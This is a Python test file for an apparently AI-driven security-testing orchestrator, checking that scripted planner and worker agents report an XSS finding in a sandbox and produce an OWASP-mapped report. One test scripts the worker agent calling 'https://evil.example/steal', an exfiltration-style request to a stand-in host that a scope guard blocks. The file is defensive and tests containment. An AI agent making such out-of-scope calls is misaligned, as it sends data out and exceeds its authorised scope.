"""Orchestrator runs the engine against a sandbox, scoped + reportable (Phase 8)."""

from __future__ import annotations

from nexxr.agent import Planner, Worker
from nexxr.contracts.product import AnalysisOrchestrator, Sandbox, Suite
from nexxr.redteam import EngineAnalysisOrchestrator
from nexxr.reporting import ReportBuilder
from nexxr.runtime.providers.fake import FakeProvider, text_response, tool_response


def _sandbox() -> Sandbox:
    return Sandbox(id="sbx_1", artifact_id="art_1", allowed_targets=frozenset({"app:8080"}), status="ready")


def _planner() -> Planner:
    return Planner(FakeProvider([
        tool_response("add_intent", {"text": "probe /login"}),
        text_response("queued"),
        tool_response("prove_goal", {"goal_id": 1, "evidence": "xss found and reported"}),
        text_response("done"),
    ]))


def _worker_reports_xss() -> Worker:
    return Worker(FakeProvider([
        tool_response("add_finding", {"summary": "Reflected XSS in /login", "severity": "high", "vuln_class": "xss"}),
        text_response("handled"),
    ]))


def test_orchestrator_satisfies_protocol() -> None:
    orch = EngineAnalysisOrchestrator(planner_factory=_planner, worker_factory=_worker_reports_xss)
    assert isinstance(orch, AnalysisOrchestrator)


async def test_run_against_sandbox_produces_a_reportable_finding() -> None:
    orch = EngineAnalysisOrchestrator(planner_factory=_planner, worker_factory=_worker_reports_xss)
    run = await orch.start_run(_sandbox(), [Suite.WEB])

    assert run.status == "done"
    assert run.sandbox_id == "sbx_1"
    assert run.suites == (Suite.WEB,)

    # the run's findings flow straight into a standards-mapped report
    report = await ReportBuilder(orch.findings_for).build(run.id)
    assert report.standards["total"] == 1
    assert report.findings[0]["vuln_class"] == "xss"
    assert any(ref["framework"] == "OWASP" for ref in report.findings[0]["standards"])


async def test_run_blocks_out_of_scope_request_but_still_completes() -> None:
    # the worker tries to reach the internet mid-run; the guard denies it, then it
    # reports the finding it legitimately found inside the sandbox.
    def worker() -> Worker:
        return Worker(FakeProvider([
            tool_response("http_request", {"url": "https://evil.example/steal"}),
            tool_response("add_finding", {"summary": "SSRF candidate", "severity": "medium", "vuln_class": "ssrf"}),
            text_response("done"),
        ]))

    orch = EngineAnalysisOrchestrator(planner_factory=_planner, worker_factory=worker)
    run = await orch.start_run(_sandbox(), [Suite.WEB])
    report = await ReportBuilder(orch.findings_for).build(run.id)
    assert report.standards["total"] == 1  # the finding was recorded; the exfil was blocked
